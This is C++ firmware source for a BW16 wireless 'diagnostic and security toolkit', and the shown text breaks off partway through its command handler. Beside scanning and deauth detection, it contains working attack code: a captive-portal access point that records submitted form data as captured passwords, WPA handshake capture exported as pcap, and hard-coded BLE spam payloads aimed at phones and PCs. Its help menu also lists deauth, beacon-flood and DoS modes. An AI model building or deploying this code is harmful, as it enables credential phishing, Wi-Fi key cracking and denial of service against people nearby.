/*
 * BW16 (RTL8720DN) Dual-Control (USB Serial + BLE UART) Wireless Diagnostic & Security Toolkit
 * Headless architecture controlled via USB Serial (115200) or BLE UART (Nordic UART Service).
 * For authorized security research, network diagnostics, and educational testing only.
 */

#include <WiFi.h>
#include "BLEDevice.h"
#include "wifi_cust_tx.h"
#include "DNSServer.h"
#include "web_pages.h"
#include "handshake_capture.h"

extern "C" {
#include "wifi_conf.h"
#include "wifi_util.h"
#include "wifi_structures.h"
size_t xPortGetFreeHeapSize(void);
}

// Nordic UART Service (NUS) UUIDs
#define UART_SERVICE_UUID      "6E400001-B5A3-F393-E0A9-E50E24DCCA9E"
#define CHARACTERISTIC_UUID_RX "6E400002-B5A3-F393-E0A9-E50E24DCCA9E"
#define CHARACTERISTIC_UUID_TX "6E400003-B5A3-F393-E0A9-E50E24DCCA9E"

#define BLE_DEV_NAME    "BW16-WiFi-Scan"
#define BLE_BUF_SIZE    240
#define BLE_CHUNK_LEN   20
#define MAX_AP_RECORDS  64
#define MAX_TARGETS     8

static const int ALL_CHANNELS[] = {
    1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13,
    36, 40, 44, 48, 52, 56, 60, 64,
    100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144,
    149, 153, 157, 161, 165
};
static const int ALL_CHANNELS_COUNT = sizeof(ALL_CHANNELS) / sizeof(ALL_CHANNELS[0]);

struct ApRecord {
    char ssid[33];
    uint8_t bssid[6];
    int32_t rssi;
    uint8_t channel;
    uint32_t security;
};

enum WorkMode {
    MODE_IDLE = 0,
    MODE_MONITOR,
    MODE_DETECT,
    MODE_DEAUTH,
    MODE_DISASSOC,
    MODE_BEACON_RANDOM,
    MODE_BEACON_CLONE,
    MODE_BEACON_CUSTOM,
    MODE_INTERFERE,
    MODE_BBH,
    MODE_DOS,
    MODE_CAPTURE,
    MODE_PORTAL,
    MODE_WEBUI,
    MODE_BLE_SPAM
};

static ApRecord g_aps[MAX_AP_RECORDS];
static volatile int g_apCount = 0;
static volatile bool g_scanDone = false;

static int g_selectedIdx[MAX_TARGETS];
static int g_selectedCount = 0;

static WorkMode g_mode = MODE_IDLE;
static int g_bandMode = 0; // 0=all, 2=2.4G, 5=5G
static int g_fixedChannel = 0; // 0=sweep, >0=locked channel
static uint16_t g_deauthReason = 0x06;
static char g_customSsid[33] = "BW16-Test-AP";
static uint8_t g_captureMode = 0; // 0=active, 1=passive, 2=high

// Detect suspected AP tracker
struct DetectApStat {
    uint8_t bssid[6];
    uint8_t ch;
    uint32_t count;
};
#define MAX_DETECT_STATS 8
static DetectApStat g_detectStats[MAX_DETECT_STATS];
static uint8_t g_detectStatsCount = 0;

// Promiscuous counters
static volatile uint32_t g_monTotalPkts = 0;
static volatile uint32_t g_monMgmtPkts = 0;
static volatile uint32_t g_monDataPkts = 0;
static volatile uint32_t g_monCtrlPkts = 0;
static volatile uint32_t g_monDeauthPkts = 0;
static int g_sweepIdx = 0;
static uint32_t g_lastTickMs = 0;

// Detect alert ring buffer (for safe printing outside ISR/callback)
struct DetectAlert {
    bool valid;
    bool isDeauth;
    uint8_t ch;
    uint16_t reason;
    uint8_t src[6];
    uint8_t dst[6];
    uint8_t bssid[6];
};
#define MAX_DETECT_QUEUE 6
static volatile DetectAlert g_detectQueue[MAX_DETECT_QUEUE];
static volatile uint8_t g_detectHead = 0;
static volatile uint8_t g_detectTail = 0;
static uint8_t g_currentDetectCh = 1;

// DeepScan promiscuous collector
static volatile bool g_deepScanActive = false;
static uint8_t g_deepScanCh = 1;

// Portal / WebUI server
static DNSServer g_dnsServer;
static WiFiServer g_webServer(80);
static bool g_portalRunning = false;
static bool g_webuiRunning = false;
static uint8_t g_portalStyle = 1;
#define MAX_PORTAL_LOGS 12
static String g_portalLogs[MAX_PORTAL_LOGS];
static uint8_t g_portalLogCount = 0;

// BLE UART
BLEService UartService(UART_SERVICE_UUID);
BLECharacteristic RxChar(CHARACTERISTIC_UUID_RX);
BLECharacteristic TxChar(CHARACTERISTIC_UUID_TX);
BLEAdvertData advData;
BLEAdvertData scnData;

volatile bool g_bleNotify = false;
String g_bleCmdQueue = "";
String g_serialBuf = "";

bool g_autoScan = false;
uint32_t g_lastAutoMs = 0;
const uint32_t AUTO_SCAN_INTERVAL_MS = 10000;

// BLE spam state
enum BleSpamType { BLE_SPAM_ALL = 0, BLE_SPAM_APPLE, BLE_SPAM_ANDROID, BLE_SPAM_WIN, BLE_SPAM_SAMSUNG };
static BleSpamType g_bleSpamType = BLE_SPAM_ALL;
static bool g_bleAdvModified = false;

// ---------------------------------------------------------------------------
// Output Helpers (USB Serial + BLE UART)
// ---------------------------------------------------------------------------
void sendOutput(const String& text) {
    Serial.print(text);

    if (BLE.connected(0) && g_bleNotify) {
        int len = text.length();
        for (int i = 0; i < len; i += BLE_CHUNK_LEN) {
            int rem = len - i;
            int chunkLen = (rem < BLE_CHUNK_LEN) ? rem : BLE_CHUNK_LEN;
            String chunk = text.substring(i, i + chunkLen);
            TxChar.writeString(chunk);
            TxChar.notify(0);
            delay(15);
        }
    }
}

void sendLine(const String& line = "") {
    sendOutput(line + "\r\n");
}

const char* modeToStr(WorkMode m) {
    switch (m) {
        case MODE_IDLE:          return "IDLE";
        case MODE_MONITOR:       return "MONITOR";
        case MODE_DETECT:        return "DETECT";
        case MODE_DEAUTH:        return "DEAUTH";
        case MODE_DISASSOC:      return "DISASSOC";
        case MODE_BEACON_RANDOM: return "BEACON_RANDOM";
        case MODE_BEACON_CLONE:  return "BEACON_CLONE";
        case MODE_BEACON_CUSTOM: return "BEACON_CUSTOM";
        case MODE_INTERFERE:     return "INTERFERE";
        case MODE_BBH:           return "BBH";
        case MODE_DOS:           return "DOS";
        case MODE_CAPTURE:       return "CAPTURE";
        case MODE_PORTAL:        return "PORTAL";
        case MODE_WEBUI:         return "WEBUI";
        case MODE_BLE_SPAM:      return "BLE_SPAM";
        default:                 return "UNKNOWN";
    }
}

const char* securityToStr(uint32_t sec) {
    switch (sec) {
        case SECURITY_OPEN:            return "OPEN";
        case SECURITY_WEP_PSK:         return "WEP";
        case SECURITY_WPA_TKIP_PSK:    return "WPA-TKIP";
        case SECURITY_WPA_AES_PSK:     return "WPA-AES";
        case SECURITY_WPA2_AES_PSK:    return "WPA2-AES";
        case SECURITY_WPA2_TKIP_PSK:   return "WPA2-TKIP";
        case SECURITY_WPA2_MIXED_PSK:  return "WPA2-MIX";
        case SECURITY_WPA_WPA2_MIXED:  return "WPA/WPA2";
        case SECURITY_WPA3_AES_PSK:    return "WPA3";
        case SECURITY_WPA2_WPA3_MIXED: return "WPA2/WPA3";
        default:                       return "OTHER";
    }
}

static bool isChannelAllowed(int ch, int bandMode) {
    if (bandMode == 2) return ch <= 14;
    if (bandMode == 5) return ch >= 36;
    return true;
}

static void randomMac(uint8_t* mac) {
    for (int i = 0; i < 6; i++) mac[i] = (uint8_t)random(0, 256);
    mac[0] = (mac[0] & 0xFE) | 0x02; // unicast, locally administered
}

static void formatMac(const uint8_t* mac, char* out) {
    snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

// ---------------------------------------------------------------------------
// Promiscuous Callbacks
// ---------------------------------------------------------------------------
static void promiscCallback(unsigned char* buf, unsigned int len, void* userdata) {
    (void)userdata;
    if (!buf || len < 24) return;

    uint16_t fc = (uint16_t)buf[0] | ((uint16_t)buf[1] << 8);
    uint8_t type = (fc >> 2) & 0x03;
    uint8_t subtype = (fc >> 4) & 0x0F;

    if (g_deepScanActive) {
        // Beacon (8) or Probe Response (5)
        if (type == 0 && (subtype == 8 || subtype == 5) && len > 38) {
            const uint8_t* bssid = buf + 16;
            // Deduplicate by BSSID
            bool exists = false;
            for (int i = 0; i < g_apCount; i++) {
                if (memcmp(g_aps[i].bssid, bssid, 6) == 0) {
                    exists = true;
                    break;
                }
            }
            if (!exists && g_apCount < MAX_AP_RECORDS) {
                // Parse SSID IE (tag 0) starting at offset 36
                int pos = 36;
                char ssidBuf[33] = "<Hidden>";
                while (pos + 2 <= (int)len) {
                    uint8_t tag = buf[pos];
                    uint8_t tlen = buf[pos + 1];
                    if (pos + 2 + tlen > (int)len) break;
                    if (tag == 0) {
                        int copyLen = (tlen > 32) ? 32 : tlen;
                        if (copyLen > 0) {
                            memcpy(ssidBuf, buf + pos + 2, copyLen);
                            ssidBuf[copyLen] = '\0';
                        }
                        break;
                    }
                    pos += 2 + tlen;
                }
                ApRecord& ap = g_aps[g_apCount];
                strncpy(ap.ssid, ssidBuf, 32);
                ap.ssid[32] = '\0';
                memcpy(ap.bssid, bssid, 6);
                ap.rssi = -70; // Promiscuous fallback RSSI
                ap.channel = g_deepScanCh;
                ap.security = SECURITY_WPA2_AES_PSK;
                g_apCount++;
            }
        }
        return;
    }

    if (g_mode == MODE_MONITOR) {
        g_monTotalPkts++;
        if (type == 0) {
            g_monMgmtPkts++;
            if (subtype == 0x0C || subtype == 0x0A) {
                g_monDeauthPkts++;
            }
        } else if (type == 2) {
            g_monDataPkts++;
        } else if (type == 1) {
            g_monCtrlPkts++;
        }
        return;
    }

    if (g_mode == MODE_DETECT) {
        if (type == 0 && (subtype == 0x0C || subtype == 0x0A)) {
            uint8_t nextHead = (g_detectHead + 1) % MAX_DETECT_QUEUE;
            if (nextHead != g_detectTail) {
                volatile DetectAlert& a = g_detectQueue[g_detectHead];
                a.valid = true;
                a.isDeauth = (subtype == 0x0C);
                a.ch = g_currentDetectCh;
                a.reason = (len >= 26) ? ((uint16_t)buf[24] | ((uint16_t)buf[25] << 8)) : 0;
                for (int i = 0; i < 6; i++) {
                    a.dst[i] = buf[4 + i];
                    a.src[i] = buf[10 + i];
                    a.bssid[i] = buf[16 + i];
                }
                g_detectHead = nextHead;
            }
        }
        return;
    }

    if (g_mode == MODE_CAPTURE) {
        hsProcessPacket(buf, len);
    }
}

static void stopPromisc() {
    wifi_set_promisc(RTW_PROMISC_DISABLE, NULL, 0);
}

static void startPromisc() {
    wifi_set_promisc(RTW_PROMISC_ENABLE, promiscCallback, 1);
}

// ---------------------------------------------------------------------------
// Scanning & Results
// ---------------------------------------------------------------------------
rtw_result_t scanResultHandler(rtw_scan_handler_result_t* malloced_scan_result) {
    if (malloced_scan_result->scan_complete != RTW_TRUE) {
        rtw_scan_result_t* rec = &malloced_scan_result->ap_details;
        if (g_apCount < MAX_AP_RECORDS) {
            ApRecord& ap = g_aps[g_apCount];
            int ssidLen = rec->SSID.len;
            if (ssidLen > 32) ssidLen = 32;
            memcpy(ap.ssid, rec->SSID.val, ssidLen);
            ap.ssid[ssidLen] = '\0';
            if (ssidLen == 0) {
                strcpy(ap.ssid, "<Hidden>");
            }
            memcpy(ap.bssid, rec->BSSID.octet, 6);
            ap.rssi = rec->signal_strength;
            ap.channel = rec->channel;
            ap.security = rec->security;
            g_apCount++;
        }
    } else {
        g_scanDone = true;
    }
    return RTW_SUCCESS;
}

void sortApsByRssi() {
    for (int i = 0; i < g_apCount - 1; i++) {
        for (int j = i + 1; j < g_apCount; j++) {
            if (g_aps[j].rssi > g_aps[i].rssi) {
                ApRecord tmp = g_aps[i];
                g_aps[i] = g_aps[j];
                g_aps[j] = tmp;
            }
        }
    }
}

void printApTable(int bandFilter) {
    int shown = 0;
    int count24 = 0;
    int count5 = 0;
    char buf[160];

    sendLine("----------------------------------------------------------------");
    sendLine("Idx | Band | CH  | RSSI | Security  | BSSID             | SSID");
    sendLine("----------------------------------------------------------------");

    for (int i = 0; i < g_apCount; i++) {
        bool is5g = (g_aps[i].channel >= 36);
        if (is5g) count5++; else count24++;

        if (bandFilter == 2 && is5g) continue;
        if (bandFilter == 5 && !is5g) continue;

        shown++;
        snprintf(buf, sizeof(buf),
                 "%2d  | %s | %3d | %4ld | %-9s | %02X:%02X:%02X:%02X:%02X:%02X | %s",
                 i + 1,
                 is5g ? "5G  " : "2.4G",
                 g_aps[i].channel,
                 (long)g_aps[i].rssi,
                 securityToStr(g_aps[i].security),
                 g_aps[i].bssid[0], g_aps[i].bssid[1], g_aps[i].bssid[2],
                 g_aps[i].bssid[3], g_aps[i].bssid[4], g_aps[i].bssid[5],
                 g_aps[i].ssid);
        sendLine(String(buf));
    }

    sendLine("----------------------------------------------------------------");
    snprintf(buf, sizeof(buf), "Total: %d APs (2.4G: %d, 5G: %d), Shown: %d",
             g_apCount, count24, count5, shown);
    sendLine(String(buf));
}

void runWifiScan(int bandFilter) {
    if (g_mode != MODE_IDLE) {
        sendLine("[!] Busy in mode " + String(modeToStr(g_mode)) + ". Send 'stop' first.");
        return;
    }
    g_apCount = 0;
    g_selectedCount = 0;
    g_scanDone = false;

    sendLine("[*] Scanning 2.4G/5G Wi-Fi...");
    if (wifi_scan_networks(scanResultHandler, NULL) != RTW_SUCCESS) {
        sendLine("[!] Wi-Fi scan failed to start.");
        return;
    }

    uint32_t startMs = millis();
    while (!g_scanDone && (millis() - startMs < 8000)) {
        delay(50);
    }

    sortApsByRssi();
    printApTable(bandFilter);
}

void runDeepScan(int bandFilter) {
    if (g_mode != MODE_IDLE) {
        sendLine("[!] Busy in mode " + String(modeToStr(g_mode)) + ". Send 'stop' first.");
        return;
    }
    g_apCount = 0;
    g_selectedCount = 0;
    g_scanDone = false;

    sendLine("[*] Scanning 2.4G/5G Wi-Fi (Deep Scan)...");
    if (wifi_scan_networks(scanResultHandler, NULL) == RTW_SUCCESS) {
        uint32_t startMs = millis();
        while (!g_scanDone && (millis() - startMs < 8000)) {
            delay(50);
        }
    }

    // Channel-by-channel promiscuous sweep to discover hidden/quiet APs
    g_deepScanActive = true;
    startPromisc();
    for (int i = 0; i < ALL_CHANNELS_COUNT; i++) {
        int ch = ALL_CHANNELS[i];
        if (!isChannelAllowed(ch, bandFilter)) continue;
        g_deepScanCh = (uint8_t)ch;
        wext_set_channel(WLAN0_NAME, ch);
        delay(120);
    }
    stopPromisc();
    g_deepScanActive = false;

    sortApsByRssi();
    printApTable(bandFilter);
}

// ---------------------------------------------------------------------------
// BLE Advertisement Helpers
// ---------------------------------------------------------------------------
void restoreBleUartAdv() {
    if (!g_bleAdvModified) return;
    BLE.configAdvert()->stopAdv();
    advData.clear();
    advData.addFlags(GAP_ADTYPE_FLAGS_GENERAL | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    advData.addCompleteName(BLE_DEV_NAME);
    BLE.configAdvert()->setAdvData(advData);
    BLE.configAdvert()->startAdv();
    g_bleAdvModified = false;
}

void bleWriteCB(BLECharacteristic* chr, uint8_t connID) {
    (void)connID;
    if (chr->getDataLen() > 0) {
        g_bleCmdQueue += chr->readString();
        if (!g_bleCmdQueue.endsWith("\n")) {
            g_bleCmdQueue += "\n";
        }
    }
}

void bleNotifCB(BLECharacteristic* chr, uint8_t connID, uint16_t cccd) {
    (void)chr;
    (void)connID;
    g_bleNotify = (cccd & GATT_CLIENT_CHAR_CONFIG_NOTIFY) != 0;
}

void setupBleUart() {
    advData.addFlags(GAP_ADTYPE_FLAGS_GENERAL | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    advData.addCompleteName(BLE_DEV_NAME);
    scnData.addCompleteServices(BLEUUID(UART_SERVICE_UUID));

    RxChar.setWriteProperty(true);
    RxChar.setWritePermissions(GATT_PERM_WRITE);
    RxChar.setWriteCallback(bleWriteCB);
    RxChar.setBufferLen(BLE_BUF_SIZE);

    TxChar.setReadProperty(true);
    TxChar.setReadPermissions(GATT_PERM_READ);
    TxChar.setNotifyProperty(true);
    TxChar.setCCCDCallback(bleNotifCB);
    TxChar.setBufferLen(BLE_BUF_SIZE);

    UartService.addCharacteristic(RxChar);
    UartService.addCharacteristic(TxChar);

    BLE.init();
    BLE.configAdvert()->setAdvData(advData);
    BLE.configAdvert()->setScanRspData(scnData);
    BLE.configServer(1);
    BLE.addService(UartService);
    BLE.beginPeripheral();
}

void broadcastBleSpamStep() {
    // Raw BLE AD structures: [Length, Type(0xFF = Manufacturer Specific), Data...]
    static const uint8_t APPLE_PAYLOAD[] = {
        21, 0xFF,
        0x4C, 0x00, 0x07, 0x19, 0x07, 0x02, 0x20, 0x75, 0xAA, 0x30,
        0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x00, 0x00, 0x00
    };
    static const uint8_t WIN_PAYLOAD[] = {
        10, 0xFF,
        0x06, 0x00, 0x03, 0x00, 0x80, 0x42, 0x57, 0x31, 0x36
    };
    static const uint8_t ANDROID_PAYLOAD[] = {
        9, 0xFF,
        0xE0, 0x00, 0x2C, 0xFE, 0x00, 0x01, 0x02, 0x03
    };
    static const uint8_t SAMSUNG_PAYLOAD[] = {
        15, 0xFF,
        0x75, 0x00, 0x42, 0x09, 0x81, 0x02, 0x14, 0x15, 0x03, 0x21, 0x01, 0x09, 0xEF, 0x0C
    };

    int pick = (g_bleSpamType == BLE_SPAM_ALL) ? random(0, 4) :
               (g_bleSpamType == BLE_SPAM_APPLE ? 0 :
               (g_bleSpamType == BLE_SPAM_ANDROID ? 1 :
               (g_bleSpamType == BLE_SPAM_WIN ? 2 : 3)));

    BLE.configAdvert()->stopAdv();
    advData.clear();
    advData.addFlags(GAP_ADTYPE_FLAGS_GENERAL | GAP_ADTYPE_FLAGS_BREDR_NOT_SUPPORTED);
    if (pick == 0) {
        advData.addData(APPLE_PAYLOAD, sizeof(APPLE_PAYLOAD));
    } else if (pick == 1) {
        advData.addData(ANDROID_PAYLOAD, sizeof(ANDROID_PAYLOAD));
    } else if (pick == 2) {
        advData.addData(WIN_PAYLOAD, sizeof(WIN_PAYLOAD));
    } else {
        advData.addData(SAMSUNG_PAYLOAD, sizeof(SAMSUNG_PAYLOAD));
    }
    BLE.configAdvert()->setAdvData(advData);
    BLE.configAdvert()->startAdv();
    g_bleAdvModified = true;
}

// ---------------------------------------------------------------------------
// Portal / Web Server
// ---------------------------------------------------------------------------
void stopPortal() {
    if (!g_portalRunning && !g_webuiRunning) return;
    g_dnsServer.stop();
    g_webServer.stop();
    g_portalRunning = false;
    g_webuiRunning = false;
    wifi_off();
    delay(200);
    wifi_on(RTW_MODE_STA);
    sendLine("[*] AP Web server stopped, Wi-Fi restored to STA mode.");
}

void startPortal(const char* ssid, int ch, uint8_t style) {
    char apSsid[33];
    strncpy(apSsid, ssid, 32);
    apSsid[32] = '\0';
    char chStr[4];
    snprintf(chStr, sizeof(chStr), "%d", ch);
    g_portalStyle = (style >= 1 && style <= 3) ? style : 1;

    wifi_off();
    delay(200);
    wifi_on(RTW_MODE_AP);
    delay(200);
    WiFi.apbegin(apSsid, (char*)"", chStr, 0);
    delay(300);

    g_dnsServer.setResolvedIP(192, 168, 1, 1);
    g_dnsServer.begin();
    g_webServer.begin();
    g_portalRunning = true;
    g_mode = MODE_PORTAL;

    sendLine(String("[*] Portal AP started: SSID=\"") + apSsid + "\" CH=" + String(ch) +
             " Style=" + String(g_portalStyle) + " IP=192.168.1.1");
}

void startWebUI() {
    wifi_off();
    delay(200);
    wifi_on(RTW_MODE_AP);
    delay(200);
    WiFi.apbegin((char*)"BW16-WebUI", (char*)"1234567890", (char*)"1", 0);
    delay(300);

    g_webServer.begin();
    g_webuiRunning = true;
    g_mode = MODE_WEBUI;
    sendLine("[*] WebUI AP started: SSID=\"BW16-WebUI\" PASS=\"1234567890\" URL=http://192.168.1.1");
}

static void sendPcapHttpDownload(WiFiClient& client) {
    uint32_t totalLen = 24;
    if (g_hs.hasBeacon && g_hs.beaconFrame.length > 0) totalLen += 16 + g_hs.beaconFrame.length;
    for (int i = 0; i < HS_MAX_FRAMES; i++) {
        if (g_hs.frames[i].length > 0) totalLen += 16 + g_hs.frames[i].length;
    }
    client.print("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n");
    client.print("Content-Disposition: attachment; filename=\"handshake.pcap\"\r\n");
    client.print("Content-Length: " + String(totalLen) + "\r\nConnection: close\r\n\r\n");

    uint8_t gh[24] = {
        0xd4, 0xc3, 0xb2, 0xa1, 0x02, 0x00, 0x04, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0xff, 0xff, 0x00, 0x00, 0x69, 0x00, 0x00, 0x00
    };
    client.write(gh, 24);

    auto writePkt = [&](const uint8_t* data, uint16_t len, uint32_t tsUs) {
        uint8_t ph[16];
        uint32_t sec = millis() / 1000;
        memcpy(ph, &sec, 4);
        memcpy(ph + 4, &tsUs, 4);
        uint32_t l32 = len;
        memcpy(ph + 8, &l32, 4);
        memcpy(ph + 12, &l32, 4);
        client.write(ph, 16);
        client.write(data, len);
    };

    if (g_hs.hasBeacon && g_hs.beaconFrame.length > 0) {
        writePkt(g_hs.beaconFrame.data, g_hs.beaconFrame.length, 0);
    }
    for (int i = 0; i < HS_MAX_FRAMES; i++) {
        if (g_hs.frames[i].length > 0) {
            writePkt(g_hs.frames[i].data, g_hs.frames[i].length, (uint32_t)(i + 1) * 1000);
        }
    }
}

void handlePortalClients() {
    WiFiClient client = g_webServer.available();
    if (!client) return;

    uint32_t t0 = millis();
    String req = "";
    int contentLen = 0;
    while (client.connected() && (millis() - t0 < 1000)) {
        if (client.available()) {
            String line = client.readStringUntil('\n');
            req += line + "\n";
            if (line.startsWith("Content-Length:") || line.startsWith("content-length:")) {
                contentLen = line.substring(15).toInt();
            }
            if (line == "\r" || line.length() == 0) break;
        }
    }

    String body = "";
    if (contentLen > 0 && contentLen < 512) {
        uint32_t b0 = millis();
        while ((int)body.length() < contentLen && (millis() - b0 < 1000)) {
            if (client.available()) body += (char)client.read();
        }
    }

    if (g_webuiRunning) {
        if (req.startsWith("GET /download")) {
            sendPcapHttpDownload(client);
        } else if (req.startsWith("GET /beacon?")) {
            int sIdx = req.indexOf("ssid=");
            String newSsid = "BW16-WebUI-Beacon";
            if (sIdx >= 0) {
                int endIdx = req.indexOf('&', sIdx);
                if (endIdx < 0) endIdx = req.indexOf(' ', sIdx);
                if (endIdx > sIdx + 5) newSsid = req.substring(sIdx + 5, endIdx);
            }
            sendLine("[WEBUI] Custom Beacon requested: " + newSsid);
            client.print("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: close\r\n\r\n");
            client.print(WEBUI_HTML_PAGE);
        } else {
            client.print("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: close\r\n\r\n");
            client.print(WEBUI_HTML_PAGE);
        }
    } else if (req.startsWith("POST /submit")) {
        if (g_portalLogCount < MAX_PORTAL_LOGS) {
            g_portalLogs[g_portalLogCount++] = body;
        }
        sendLine("[PORTAL] Submitted data: " + body);
        client.print("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: close\r\n\r\n");
        client.print(PORTAL_HTML_OK);
    } else {
        client.print("HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: close\r\n\r\n");
        const char* page = (g_portalStyle == 2) ? PORTAL_HTML_STYLE2 :
                           (g_portalStyle == 3 ? PORTAL_HTML_STYLE3 : PORTAL_HTML_STYLE1);
        client.print(page);
    }
    delay(10);
    client.stop();
}

// ---------------------------------------------------------------------------
// Mode Stop & Cleanup
// ---------------------------------------------------------------------------
void stopAllModes(bool silent = false) {
    if (g_mode == MODE_IDLE) {
        if (!silent) sendLine("[*] Already IDLE.");
        return;
    }
    stopPromisc();
    g_deepScanActive = false;
    g_hs.active = false;
    if (g_portalRunning || g_webuiRunning) stopPortal();
    if (g_bleAdvModified) restoreBleUartAdv();

    WorkMode prev = g_mode;
    g_mode = MODE_IDLE;
    if (!silent) {
        sendLine(String("[*] Stopped mode: ") + modeToStr(prev));
    }
}

// ---------------------------------------------------------------------------
// Command Handlers
// ---------------------------------------------------------------------------
void printHelp() {
    sendLine("=== BW16 Dual-Band Wireless Toolkit ===");
    sendLine("Scan & Targets:");
    sendLine("  scan [2g|5g]           - Fast Wi-Fi scan");
    sendLine("  deepscan [2g|5g]       - Channel-by-channel deep scan");
    sendLine("  auto on|off            - Auto-scan every 10s");
    sendLine("  select <1,2,..|clear>  - Select target AP indices");
    sendLine("  targets                - List selected targets");
    sendLine("Monitor & Detect:");
    sendLine("  monitor [ch|2g|5g|all] - Real-time packet rate monitor");
    sendLine("  detect [ch|2g|5g|all]  - Deauth/Disassoc frame detector");
    sendLine("  detect summary         - Show suspected APs under attack");
    sendLine("Lab Testing (Authorized Use Only):");
    sendLine("  deauth start [reason]  - Deauth selected APs");
    sendLine("  disassoc start [reason]- Disassoc selected APs");
    sendLine("  beacon random [2g|5g]  - Random SSID beacon flood");
    sendLine("  beacon clone [2g|5g]   - Clone selected AP beacons");
    sendLine("  beacon custom <ssid> [ch] - Custom SSID beacon");
    sendLine("  interfere start        - Multi-channel link interference");
    sendLine("  bbh start              - Broadcast blackhole test");
    sendLine("  dos start              - AP Auth/Assoc flood test");
    sendLine("Capture, Portal & WebUI:");
    sendLine("  capture start [active|passive|high] - EAPOL capture (1st target)");
    sendLine("  capture status         - Show M1-M4 capture progress");
    sendLine("  capture dump           - Dump Beacon + EAPOL frames as hex");
    sendLine("  portal start [style:1-3] [ssid] [ch] - Start Captive Portal AP");
    sendLine("  portal passwords       - List captured portal submissions");
    sendLine("  webui start|stop       - Start BW16-WebUI AP (192.168.1.1)");
    sendLine("BLE Adv:");
    sendLine("  ble beacon <name>      - Custom BLE name broadcast");
    sendLine("  ble spam <all|apple|android|win|samsung> - BLE adv test");
    sendLine("  ble stop               - Restore BLE UART advertisement");
    sendLine("System:");
    sendLine("  stop                   - Stop active mode & return to IDLE");
    sendLine("  info                   - Device MAC, mode, memory & BLE info");
}

void printInfo() {
    byte mac[6];
    WiFi.macAddress(mac);
    char buf[96];
    snprintf(buf, sizeof(buf), "Wi-Fi MAC : %02X:%02X:%02X:%02X:%02X:%02X",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    sendLine(String(buf));
    sendLine(String("BLE Name  : ") + BLE_DEV_NAME);
    sendLine(String("BLE State : ") + (BLE.connected(0) ? "Connected" : "Advertising"));
    sendLine(String("Work Mode : ") + modeToStr(g_mode));
    sendLine(String("Auto Scan : ") + (g_autoScan ? "ON (10s)" : "OFF"));
    sendLine(String("Targets   : ") + String(g_selectedCount));
    sendLine(String("Free Heap : ") + String((unsigned long)xPortGetFreeHeapSize()) + " bytes");
}

static bool parseBandOrChannel(const String& arg, int& bandOut, int& chOut) {
    bandOut = 0;
    chOut = 0;
    if (arg.length() == 0 || arg == "all") return true;
    if (arg == "2g" || arg == "2.4g") { bandOut = 2; return true; }
    if (arg == "5g") { bandOut = 5; return true; }
    int ch = arg.toInt();
    if (ch > 0 && ch <= 165) { chOut = ch; return true; }
    return false;
}

void handleSelectCmd(const String& arg) {
    if (arg == "clear") {
        g_selectedCount = 0;
        sendLine("[*] Cleared selected targets.");
        return;
    }
    if (g_apCount == 0) {
        sendLine("[!] No APs scanned yet. Run 'scan' first.");
        return;
    }
    g_selectedCount = 0;
    int start = 0;
    while (start < (int)arg.length() && g_selectedCount < MAX_TARGETS) {
        int comma = arg.indexOf(',', start);
        String tok = (comma < 0) ? arg.substring(start) : arg.substring(start, comma);
        tok.trim();
        int idx = tok.toInt() - 1; // 1-based to 0-based
        if (idx >= 0 && idx < g_apCount) {
            bool dup = false;
            for (int k = 0; k < g_selectedCount; k++) {
                if (g_selectedIdx[k] == idx) { dup = true; break; }
            }
            if (!dup) g_selectedIdx[g_selectedCount++] = idx;
        }
        if (comma < 0) break;
        start = comma + 1;
    }
    sendLine("[*] Selected " + String(g_selectedCount) + " target(s).");
}

void handleTargetsCmd() {
    if (g_selectedCount == 0) {
        sendLine("[*] No targets selected. Use 'select 1,2'.");
        return;
    }
    char macStr[18];
    for (int i = 0; i < g_selectedCount; i++) {
        ApRecord& ap = g_aps[g_selectedIdx[i]];
        formatMac(ap.bssid, macStr);
        sendLine("  [" + String(g_selectedIdx[i] + 1) + "] CH=" + String(ap.channel) +
                 " " + String(macStr) + " (" + String(ap.ssid) + ")");
    }
}

void handleCommand(String rawCmd) {
    rawCmd.trim();
    if (rawCmd.length() == 0) return;

    // Split command preserving case for SSIDs
    int sp1 = rawCmd.indexOf(' ');
    String cmd = (sp1 < 0) ? rawCmd : rawCmd.substring(0, sp1);
    String rest = (sp1 < 0) ? "" : rawCmd.substring(sp1 + 1);
    rest.trim();
    cmd.toLowerCase();

    String restLower = rest;
    restLower.toLowerCase();

    if (cmd == "help" || cmd == "?") {
        printHelp();
    } else if (cmd == "info") {
        printInfo();
    } else if (cmd == "stop") {
        stopAllModes();
    } else if (cmd == "scan") {
        if (restLower == "2g" || restLower == "2.4g") runWifiScan(2);
        else if (restLower == "5g") runWifiScan(5);
        else runWifiScan(0);
    } else if (cmd == "deepscan") {
        if (restLower == "2g" || restLower == "2.4g") runDeepScan(2);
        else if (restLower == "5g") runDeepScan(5);
        else runDeepScan(0);
    } else if (cmd == "auto") {
        if (restLower == "on") {
            g_autoScan = true;
            g_lastAutoMs = millis();
            sendLine("[*] Auto-scan enabled (10s interval).");
        } else {
            g_autoScan = false;
            sendLine("[*] Auto-scan disabled.");
        }
    } else if (cmd == "select") {
        handleSelectCmd(restLower);
    } else if (cmd == "targets") {
        handleTargetsCmd();
    } else if (cmd == "monitor") {
        stopAllModes(true);
        parseBandOrChannel(restLower, g_bandMode, g_fixedChannel);
        g_monTotalPkts = g_monMgmtPkts = g_monDataPkts = g_monCtrlPkts = g_monDeauthPkts = 0;
        g_sweepIdx = 0;
        g_lastTickMs = millis();
        g_mode = MODE_MONITOR;
        if (g_fixedChannel > 0) wext_set_channel(WLAN0_NAME, g_fixedChannel);
        startPromisc();
        sendLine("[*] Monitor started.");
